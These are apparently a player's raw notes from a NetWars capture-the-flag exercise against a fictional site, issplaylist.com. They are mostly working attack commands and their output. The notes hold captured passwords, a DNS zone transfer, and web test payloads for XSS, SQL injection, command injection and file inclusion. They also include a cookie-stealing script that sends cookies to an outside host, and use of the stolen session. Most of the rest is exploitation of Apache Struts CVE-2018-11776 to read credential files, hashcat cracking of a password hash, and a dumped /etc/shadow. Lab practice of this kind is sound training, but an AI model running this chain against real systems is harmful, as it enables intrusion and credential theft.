Usernames
prosa@issplaylist.com
tomcat

Passwords:
Speed0fsound
Carolina1
Jasmine1
spacestation
spacestation
spacestation
spacestation

tacmot 

http://cam.issplaylist.com - admin/admin


***


IPs:
issplaylist.com - 10.142.146.10

ns1.sunsetisp.com - 10.142.147.5

orders.issplaylist.com - 10.142.146.30


***


DNS:
dig +short @10.142.147.5 AXFR issplaylist.com
issplaylist.com. root.issplaylist.com. 2022112801 3600 900 604800 86400
ns1.sunsetisp.com.
10.142.146.10
10 mail.issplaylist.com.
"NetWars{ReconRewards}"
10.142.145.130
10.142.145.170
10.142.145.150
10.142.147.40
10.142.145.110
10.142.146.30
10.142.146.20
10.142.145.160
10.142.146.70
10.142.145.120
10.142.146.50
10.142.146.10
issplaylist.com. root.issplaylist.com. 2022112801 3600 900 604800 86400

Camera
dig +short @10.142.147.5 A cam.issplaylist.com
10.142.145.170

***


Web Vulns:


    Cross-Site Scripting: Josh<script>alert(1);</script>
    SQL Injection: Josh'
    Command Injection: Josh; id; ls
    Remote File Include: http://www.clippedbin.com
    Local File IncludeI: /etc/passwd

'':!--"<XSS>=&{()}

<script>alert(1);</script>


***


<script>document.location='http://10.142.148.6:8080/?'+document.cookie;</script>
"wwwlogincookie": "0f186582606b62965d90e772e76a8a5620b11af9"

document.cookie="wwwlogincookie=0f186582606b62965d90e772e76a8a5620b11af9"
curl -b wwwlogincookie=0f186582606b62965d90e772e76a8a5620b11af9 "http://www.issplaylist.com/admin.html"


***


Webpage enumeration:
nmap --script=http-enum www.issplaylist.com

| http-enum: 
|   /admin.html: Possible admin folder
|_  /README.txt: Interesting, a readme.

http://www.issplaylist.com/admin.html


nmap --script=http-enum orders.issplaylist.com

/robots.txt

# NetWars{UsefulRecon}
User-agent: *
Disallow: docs
Disallow: host-manager
Disallow: examples
Disallow: manager
Disallow: struts2-showcase-2.3.14
Disallow: /showcase/help.action
Disallow: showcase


***


Apache Struts CVE: CVE-2018-11776

exploit/multi/http/struts2_namespace_ognl

python Desktop/struts_exploit.py -u http://orders.issplaylist.com/showcase/help.action --exploit -c 'cat /etc/passwd'

python Desktop/struts_exploit.py -u http://orders.issplaylist.com/showcase/help.action --exploit -c 'cat /opt/tomcat/webapps/ROOT/Flag.txt'

> .htpasswd
> Flag.txt
> RELEASE-NOTES.txt
> WEB-INF
> asf-logo-wide.svg
> bg-button.png
> bg-middle.png
> bg-nav-item.png
> bg-nav.png
> bg-upper.png
> css
> favicon.ico
> fonts
> index.html
> index.jsp
> logo.png
> robots.txt
> tomcat-power.gif
> tomcat.css
> tomcat.gif
> tomcat.png
> tomcat.svg
> webfonts



python Desktop/struts_exploit.py -u http://orders.issplaylist.com/showcase/help.action --exploit -c 'ls -a /opt/tomcat/webapps/ROOT'
python Desktop/struts_exploit.py -u http://orders.issplaylist.com/showcase/help.action --exploit -c 'cat /opt/tomcat/webapps/ROOT/.htpasswd'

# NetWars{WebPasswordHashes}
tomcat:$apr1$d576nE7M$UK.ZbyzeReAsq0cdrk2yP/


***

hashcat Desktop/iss.hashes --identify

      # | Name                                                | Category
  ======+=====================================================+======================================
   1600 | Apache $apr1$ MD5, md5apr1, MD5 (APR)               | FTP, HTTP, SMTP, LDAP Server


hashcat -a 0 -m 1600 Desktop/iss.hashes /usr/share/wordlists/passwords.txt

$apr1$d576nE7M$UK.ZbyzeReAsq0cdrk2yP/:tacmot


***

**sudo -l**
Matching Defaults entries for tomcat on c3cf8ea958d7:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User tomcat may run the following commands on c3cf8ea958d7:
    (root) NOPASSWD: /bin/chmod, /bin/chown, /bin/chgrp


***

cat /etc/shadow
root:$1$MSizuWec$HYoBof/D0uPC/hJ6VgleS0:0:99999:7::NetWars{ShadowSuccess}:
daemon:*:18198:0:99999:7:::
bin:*:18198:0:99999:7:::
sys:*:18198:0:99999:7:::
sync:*:18198:0:99999:7:::
games:*:18198:0:99999:7:::
man:*:18198:0:99999:7:::
lp:*:18198:0:99999:7:::
mail:*:18198:0:99999:7:::
news:*:18198:0:99999:7:::
uucp:*:18198:0:99999:7:::
proxy:*:18198:0:99999:7:::
www-data:*:18198:0:99999:7:::
backup:*:18198:0:99999:7:::
list:*:18198:0:99999:7:::
irc:*:18198:0:99999:7:::
gnats:*:18198:0:99999:7:::
sshd:*:18198:0:99999:7:::
nobody:*:18198:0:99999:7:::
_apt:*:18198:0:99999:7:::
messagebus:*:18206:0:99999:7:::
tomcat:$1$E7pgiceU$cttdPDI5AkzsQN5nfDCF.1:18206:0:99999:7:::
jorestes:$1$yMOrG0sS$Zvu186yAgemOr9dD/bjQn1:18204:0:99999:7:::
pemma:$1$xILuqV5/$p5IpFlNopnhlkGC/ElSXR0:18204:0:99999:7:::
cghislaine:$1$xILuqV5/$p5IpFlNopnhlkGC/ElSXR0:18204:0:99999:7:::
asayaka:$1$NdTXicah$q8l7OLDBc11QqRX9NTbrc0:18204:0:99999:7:::
